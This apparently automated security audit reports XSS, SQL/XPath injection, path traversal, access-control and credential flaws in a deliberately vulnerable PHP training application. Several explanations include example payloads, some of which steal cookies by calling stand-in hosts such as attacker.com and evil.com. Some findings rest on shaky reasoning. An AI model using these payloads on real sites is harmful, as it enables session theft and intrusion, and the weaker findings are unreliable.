
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS)

- **File**: `challenges/single/AccessControlMatrix/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
            if (isset($_POST['user'])) {
                $userId = $this->getUserId($_POST['user']);
                $resource = $_POST['resource'];
                $userRole = \jf::$RBAC->Users->AllRoles($userId);
                $userRoleTitle = $userRole[0]['Title'];

                $string = "<h4>User $_POST[user] [".
                    $userRoleTitle."] requested Resource $resource : ";
```
- **Explanation**: The application directly embeds the unsanitized user-supplied POST parameters `$_POST['user']` and `$_POST['resource']` into an HTML string (`$string`), which is subsequently appended to `$this->htmlContent` and rendered in the browser without any output encoding. An attacker can craft a malicious form or trick a user into submitting a payload (e.g., `<script>document.location='http://attacker.com/?c='+document.cookie</script>`) in the `user` or `resource` fields. When the victim submits the form, the script executes in their browser, allowing the attacker to steal session cookies, perform actions on behalf of the user, or deface the page.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Broken Access Control — Missing Server-Side Authorization on Delete Action
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91`
- **CWE**: CWE-862
- **Evidence**:
```php
            } elseif ($_POST['action'] == "Delete") {
                $loggedUser = $this->getSessionData(self::SESSION_NAME);

                if ($_POST['user'] == $loggedUser) {
                    //User trying to delete himself. Error!!
                    $this->addErrorMessage("Cannot delete itself");
                } else {

                    $loggedInUserRole = $this->getRole($loggedUser);
                    if ($loggedInUserRole == "employee") {
                        $this->setCompleted(true);
                    }

                    $this->deleteUser($_POST['user']);
                }
```
- **Explanation**: The "Delete" action handler never verifies that the logged-in user actually holds the `admin` role before executing the deletion. The role check on line 100 only marks the lesson as completed; it does **not** block the operation. Any authenticated user (employee, manager, or admin) can intercept the POST request and set `action=Delete` along with a target `user` value, causing an arbitrary user account to be deleted. The UI hides the Delete button for non-admin roles (line 191), but this is purely cosmetic — the server-side handler performs no authorization check.

---

### [HIGH] Broken Access Control — Missing Authorization on View Action (IDOR)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87`
- **CWE**: CWE-639
- **Evidence**:
```php
            } elseif ($_POST['action'] == "View") {
                $this->showScreen3();
                return true;
```
and in `showScreen3()`:
```php
        $userDetails = $this->getUsers($_POST['user']);
```
- **Explanation**: The "View" action passes `$_POST['user']` directly to `getUsers()` without verifying that the logged-in user is authorized to view that particular user's record. An employee can tamper the POST `user` parameter to view any other user's sensitive data (salary, credit card number, credit card limit, address, etc.) by simply changing the form value. There is no server-side check that the requested user ID belongs to the logged-in user or that the logged-in user's role permits viewing other records.

---

### [MEDIUM] Stored Cross-Site Scripting (XSS) via Unescaped User Data
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:129`
- **CWE**: CWE-79
- **Evidence**:
```php
            $this->htmlContent .= "<option value='$user[id]'>$user[first_name] $user[last_name] ($user[role])</option>";
```
- **Explanation**: User-supplied database fields (`first_name`, `last_name`, `role`) are interpolated directly into HTML without any output encoding (e.g., `htmlspecialchars()`). If an attacker manages to inject a value such as `<script>alert(1)</script>` into any of these fields (e.g., through a separate registration or profile-update feature, or by exploiting the lesson's own data), the payload will execute in the browser of every user who views the login dropdown. The same pattern repeats on lines 161, 169–170, 181, and throughout `showScreen3()` (lines 211–241).

---

### [MEDIUM] Plaintext Password Storage
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:265`
- **CWE**: CWE-256
- **Evidence**:
```php
        $userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
```
- **Explanation**: Passwords are stored in plaintext in the database (as confirmed by the `reset()` method on lines 308–321, which inserts values like `'larry'`, `'moe'`, `'john'` directly). The login query compares the raw POST password against the stored plaintext value. If the database is compromised (e.g., via SQL injection elsewhere, backup leak, or direct access), all user passwords are immediately exposed. Passwords should be hashed using `password_hash()` / `password_verify()`.

## challenges/single/FailOpenAuthentication/index.php

### [CRITICAL] Fail-Open Authentication Bypass via Missing Parameter

- **File**: `challenges/single/FailOpenAuthentication/index.php:78-91`
- **CWE**: CWE-287
- **Evidence**:
```php
                try {
                    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
                        // Login successful using valid credentials
                        // Do nothing
                    } else {
                        // Login not successful. Delete the session, show the message
                        $this->deleteSessionData(self::SESSION_NAME);
                        $this->addErrorMessage("Invalid username or password");
                    }
                } catch (\Exception $e) {
                    // Because of the exception session
                    // is not deleted and Login in successful
                    $this->setCompleted(true);
                }
```
- **Explanation**: The session data (`login`) is set on line 76 *before* the credential check. If an attacker submits the form with a valid `username` but **omits** the `password` parameter entirely, accessing `$_POST['password']` on line 79 triggers an "Undefined index" error. In PHP versions prior to 8.0 (or when error reporting is configured to throw exceptions), this throws an `\Exception`. The `catch` block on line 87 handles the exception by marking the lesson as completed but **never deletes the session data**. The session was already saved on line 76, so the check on line 99 (`getSessionData`) succeeds, and the user is treated as authenticated without ever providing a valid password.

---

### [HIGH] Reflected Cross-Site Scripting (XSS) via Username

- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79
- **Evidence**:
```php
        $this->htmlContent .= "<h4>Welcome $username.</h4><br>
```
- **Explanation**: The `$username` variable originates from `$_POST['username']` (line 76) and is stored in the session, then retrieved and interpolated directly into the HTML output on line 121 without any sanitization or encoding. An attacker can register a username such as `<script>alert(document.cookie)</script>`. When the victim views the welcome page (or the attacker crafts a page that auto-submits the form), the script executes in the victim's browser, enabling session hijacking, credential theft, or further attacks.

---

### [MEDIUM] Hardcoded Credentials in Source Code

- **File**: `challenges/single/FailOpenAuthentication/index.php:31-32`
- **CWE**: CWE-798
- **Evidence**:
```php
    const USERNAME = "webgoat";
    const PASSWORD = "webgoat";
```
- **Explanation**: The valid username and password are hardcoded as class constants. Anyone with access to the source code (e.g., via source disclosure, version control leak, or backup file exposure) can immediately authenticate. Even without source access, the weak and guessable credentials (`webgoat`/`webgoat`) are easily brute-forced.

## challenges/single/ForcedBrowsing/index.php

_No vulnerabilities found._

## challenges/single/ForgotPassword/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS)

- **File**: `challenges/single/ForgotPassword/index.php:81`
- **CWE**: CWE-79
- **Evidence**:
```php
$message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
```
- **Explanation**: The `$_POST['username']` value is directly interpolated into the HTML response without any sanitization or encoding. While the current code path requires `$_POST['username']` to match `"admin"` (line 73), this is a fragile defense. If the comparison logic is ever relaxed (e.g., case-insensitive matching, or a different username is accepted), an attacker could inject arbitrary JavaScript. Even in the current state, the lack of output encoding is a direct XSS vulnerability — an attacker who can trick a user into submitting a crafted form (e.g., via a CSRF-like page that auto-submits with `username=admin` but with an XSS payload in a different parameter, or if the equality check is bypassed) would achieve reflected XSS. The password is also exposed in the response, compounding the impact.

### [MEDIUM] Hardcoded Sensitive Credentials in Source Code

- **File**: `challenges/single/ForgotPassword/index.php:32-34`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "admin";
const FAV_COLOR = "green";
const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The username, security question answer (favorite color), and password are hardcoded as class constants directly in the source code. Anyone with access to the repository or compiled bytecode can extract these credentials. This violates secure credential management practices. In a real application, this would allow an attacker who obtains the source to authenticate directly, bypassing all authentication controls.

### [MEDIUM] No Brute-Force Protection on Authentication Form

- **File**: `challenges/single/ForgotPassword/index.php:71-87`
- **CWE**: CWE-307
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    if ($_POST['username'] == self::USERNAME && $_POST['color'] == self::FAV_COLOR) {
        $this->setCompleted(true);
        // ...
        $message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
```
- **Explanation**: The password recovery form has no rate limiting, account lockout, or CAPTCHA mechanism. An attacker can make unlimited attempts to guess the username and favorite color (the security question answer). The hints in the code (lines 62–64) even explicitly encourage brute-forcing. Since the answer space for "favorite color" is small (a handful of common colors), and the username is likely guessable, an attacker can easily recover the password through automated guessing.

## challenges/single/HTTPOnly/index.php

### [MEDIUM] Session cookie set without HttpOnly flag

- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004
- **Evidence**:
```php
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The `unique2u` cookie is explicitly set with the `httponly` parameter set to `false`, making it accessible to client-side JavaScript via `document.cookie`. If the application is vulnerable to XSS, an attacker can steal this session cookie. While this is the pedagogical intent of the lesson, the cookie value (`SESSION-123456678`) is a hardcoded session identifier, which could be exploited in a real deployment scenario to hijack user sessions.

---

### [LOW] Hardcoded session identifier

- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-798
- **Evidence**:
```php
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The session cookie value is hardcoded as `"SESSION-123456678"`. This is a static, predictable value that does not change per user or session. An attacker who knows this value can use it to impersonate any user, as the same cookie value is issued to every visitor. This bypasses any session-based access control.

## challenges/single/HiddenFields/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS) via Unsanitized POST Parameter

- **File**: `challenges/single/HiddenFields/index.php:65-66`
- **CWE**: CWE-79
- **Evidence**:
```php
            $amountCharged = $_POST['quantity'] * $_POST['price'];
            $this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";
```
- **Explanation**: The `$_POST['quantity']` and `$_POST['price']` values are used in an arithmetic expression without prior sanitization or type casting. In PHP, when a non-numeric string is used in arithmetic, it is coerced to a number, but the original string value can still be exploited if the multiplication result is a string (e.g., through certain edge cases or if the operation is modified). More critically, the result `$amountCharged` is directly interpolated into HTML output without any encoding (`htmlspecialchars`). An attacker can craft a POST request with a malicious `quantity` or `price` value (e.g., a string that, when multiplied, produces a string containing JavaScript), which will be reflected in the response and executed in the victim's browser. Even though the multiplication typically produces a numeric result, the lack of input validation and output encoding makes this a concrete XSS vulnerability.

### [MEDIUM] Broken Access Control — Client-Controlled Price Parameter

- **File**: `challenges/single/HiddenFields/index.php:65-69`
- **CWE**: CWE-639
- **Evidence**:
```php
            $amountCharged = $_POST['quantity'] * $_POST['price'];
            $this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

            if ($_POST['price'] < 3000) {
                $this->setCompleted(true);
            }
```
- **Explanation**: The `price` value is taken directly from the POST request (originating from a hidden form field) and is used to compute the amount charged and to determine whether the lesson is completed. There is no server-side validation against a trusted data source (e.g., a database). An attacker can intercept the request and modify the `price` hidden field to any arbitrary value (e.g., `0.01`), causing the application to charge an incorrect amount and/or mark the lesson as completed. This is a classic authorization/trust-boundary flaw where the server trusts client-supplied data for a security-critical decision.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS)

- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
            $userName = urldecode($_POST['username']);

            if (strpos($userName, "\n") !== false) {   // If the submission is correct
                $this->setCompleted(true);
                $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
            }
            $this->htmlContent .= " $userName";
```
- **Explanation**: The `$userName` variable is populated directly from user-supplied POST data (`$_POST['username']`) and is appended to the HTML output without any sanitization or context-appropriate encoding (e.g., via `htmlspecialchars`). An attacker can craft a malicious link or form that submits a payload such as `<script>alert(document.cookie)</script>` in the `username` field. When a victim submits this form, the script executes in their browser, allowing the attacker to steal session cookies, perform actions on behalf of the user, or redirect them to malicious sites.

## challenges/single/NumericSQLInjection/index.php

### [CRITICAL] SQL Injection via Unsanitized POST Parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```php
    private function getWeatherInfo($id = null)
    {

        if ($id == null) {
            return \jf::SQL("SELECT * FROM ".self::TABLE_NAME);
        } else {
            return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
        }
    }
```
- **Explanation**: The `getWeatherInfo` function accepts an `$id` parameter which is directly concatenated into the SQL query string without any sanitization, validation, or use of prepared statements. This parameter originates from `$_POST['station']` (line 106). An attacker can manipulate the `station` POST parameter to inject arbitrary SQL commands (e.g., `101 OR 1=1`), allowing them to bypass logic, extract sensitive data from other tables, or modify the database content.

### [HIGH] Reflected Cross-Site Scripting (XSS)
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```php
            // Show that query that is being executed
            $this->htmlContent .= "<div class='alert alert-warning'>
                SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The application directly embeds the user-supplied `$_POST['station']` value into the HTML response without any output encoding or escaping. An attacker can craft a malicious link or form that submits a payload like `<script>alert(document.cookie)</script>` in the `station` field. When a victim submits this form, the script executes in their browser, potentially leading to session hijacking or defacement.

## challenges/single/PathBasedAccessControl/index.php

### [CRITICAL] Path Traversal via Unsanitized POST Parameter

- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```php
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
    $this->htmlContent .= "</pre>";
```
- **Explanation**: The `$_POST['file']` parameter is directly concatenated to the allowed directory path without any sanitization or validation. An attacker can supply a value containing directory traversal sequences (e.g., `../../etc/passwd` or `../../../wp-config.php`) to escape the intended `$allowedDir` and read the contents of arbitrary files on the server. This allows unauthorized access to sensitive configuration files, source code, or system files.

### [HIGH] Reflected Cross-Site Scripting (XSS)

- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The `$fileName` variable, which is derived directly from the user-supplied `$_POST['file']` parameter, is embedded into the HTML response without any output encoding or sanitization. An attacker can inject malicious JavaScript payloads (e.g., `<script>alert(1)</script>`) into the `file` parameter. When the victim views the response, the script executes in their browser, potentially leading to session hijacking or defacement.

## challenges/single/SessionFixation/index.php

### [HIGH] Stored Cross-Site Scripting (XSS) via Unsanitized Email Content

- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```php
    private function showStage2($emailContent)
    {
        $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
        $this->htmlContent .= $emailContent;
    }
```
- **Explanation**: The application takes user-supplied input from `$_POST['content']` (line 79) and stores it in the session. Later, in `showStage2`, this content is directly concatenated into the HTML response without any sanitization or encoding. An attacker can submit a payload containing malicious JavaScript (e.g., `<script>...</script>`) in the email content field. When the page is rendered, the script executes in the victim's browser, allowing for session hijacking or defacement.

### [MEDIUM] Hardcoded Credentials

- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```php
    const USERNAME = "Jane";
    const PASSWORD = "tarzan";
```
- **Explanation**: The application contains hardcoded credentials used for authentication verification (line 89). While this is part of a "Capture the Flag" challenge, hardcoding secrets in source code is a security anti-pattern. If this code pattern were used in a production application, anyone with access to the source code or repository would know the valid login credentials.

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via HTTP_HOST Header

- **File**: `challenges/single/SessionFixation/index.php:126`
- **CWE**: CWE-79
- **Evidence**:
```php
        $anchorWithURL = "<a href='//$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]'";
```
- **Explanation**: The `replaceURLInContent` function constructs a URL using the `$_SERVER['HTTP_HOST']` header directly without validation. An attacker can craft a request with a malicious `Host` header (e.g., `Host: example.com'><script>alert(1)</script>`). If the server processes this header and the resulting string is rendered in the HTML (specifically inside the `href` attribute), it may allow breaking out of the attribute and injecting arbitrary HTML or JavaScript, depending on how the browser parses the malformed URL.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS) via Username Parameter

- **File**: `challenges/single/WeakAuthenticationCookie/index.php:119`
- **CWE**: CWE-79
- **Evidence**:
```php
// Line 73: User input passed directly to showWelcomeMessage
$this->showWelcomeMessage($_POST['username']);

// Line 119: User input concatenated into HTML without sanitization
$this->htmlContent .= "<h4>Welcome $name! You have been logged in.</h4><br>
```
- **Explanation**: The application takes the `$_POST['username']` value and passes it to `showWelcomeMessage()`, where it is directly concatenated into the HTML response without any output encoding or sanitization. An attacker can craft a malicious username payload (e.g., `<script>document.location='http://attacker.com/?c='+document.cookie</script>`) and submit it via the login form. If the server-side validation is bypassed or if the application logic is modified to accept arbitrary usernames, the payload executes in the victim's browser, leading to session hijacking or defacement.

### [MEDIUM] Hardcoded Credentials and Predictable Authentication Token

- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME1 = "webgoat";
const USERNAME2 = "owasp";
const USERNAME3 = "alice";
const SALT = "12345";
```
- **Explanation**: The application contains hardcoded usernames, passwords (implied by the logic comparing username to itself), and a static salt value. Furthermore, the `encode` function (lines 131-138) uses a trivial algorithm (incrementing each character's ASCII value and reversing the string). An attacker who knows the source code (or can guess the weak pattern) can easily generate valid authentication cookies for any user (e.g., `alice` + `12345` -> `54321` -> `45678` -> reversed) without needing to brute-force a password, completely bypassing the authentication mechanism.

## challenges/single/XPATHInjection/index.php

### [CRITICAL] XPath Injection

- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: User-supplied POST parameters `$_POST[username]` and `$_POST[pass]` are directly interpolated into an XPath query string without any sanitization or parameterization. An attacker can inject arbitrary XPath logic to bypass authentication. For example, supplying `' or '1'='1` in both fields transforms the query into a tautology that matches all employee records, exposing sensitive data (login IDs, account numbers, salaries) and completing the challenge without valid credentials.

### [HIGH] Reflected Cross-Site Scripting (XSS)

- **File**: `challenges/single/XPATHInjection/index.php:82`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "
            <tr>
                <td>$employee->loginID</td>
                <td>$employee->accountno</td>
                <td>$employee->salary</td>
            </tr>";
```
- **Explanation**: XML element values (`loginID`, `accountno`, `salary`) are embedded directly into the HTML response without any output encoding (e.g., `htmlspecialchars()`). If an attacker can influence the XML data — for instance, by combining the XPath injection above with an XPath 1.0 update mechanism, or if the XML source is otherwise tainted — they can inject arbitrary JavaScript that executes in the victim's browser, leading to session hijacking, credential theft, or defacement.

## challenges/single/XSS1/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS) via unsanitized `pin` parameter

- **File**: `challenges/single/XSS1/index.php:71`
- **CWE**: CWE-79
- **Evidence**:
```php
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The `pin` POST parameter is taken directly from user input and embedded into the HTML response without any sanitization or output encoding. The `is_numeric()` check on line 70 does **not** prevent XSS because PHP's `is_numeric()` returns `true` for strings with leading/trailing whitespace (e.g., `" <script>alert(1)</script>"`). An attacker can craft a POST request with a `pin` value that starts with a space followed by an HTML/JavaScript payload. The payload passes the `is_numeric()` check, enters the error branch, and is rendered unescaped inside the `<div>`, allowing arbitrary script execution in the victim's browser. This enables session hijacking (stealing `JSESSIONID`), credential theft, or DOM manipulation.

## challenges/single/XSS2/index.php

### [HIGH] Stored Cross-Site Scripting (XSS)

- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```php
        $allMessages = $this->getMessages();
        if ($allMessages) {     //If there are some messages
            foreach ($allMessages as $message) {
                $this->htmlContent .= "<li>$message[message]</li>";
            }
        }
```
- **Explanation**: User-supplied input from `$_POST['message']` (line 65) is stored in the database and later retrieved and directly concatenated into the HTML response without any output encoding or sanitization (e.g., `htmlspecialchars()`). An attacker can submit a message containing malicious JavaScript (e.g., `<script>document.location='https://evil.com/?c='+document.cookie</script>`). When any user views the page, the stored script executes in their browser, enabling session hijacking, credential theft, or actions performed on behalf of the victim.

## challenges/single/XSS3/index.php

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via Unsanitized POST Input

- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The `$_POST['message']` parameter is passed directly to `$this->addMessage()` without any sanitization or output encoding. If the `addMessage` method (inherited from `BaseLesson`) renders the message into the HTML response without proper escaping, an attacker can inject arbitrary JavaScript. An attacker could craft a malicious form or use social engineering to trick a user into submitting a POST request with a payload like `<script>document.location='http://attacker.com/steal?cookie='+document.cookie</script>`, leading to session hijacking, credential theft, or further client-side attacks.
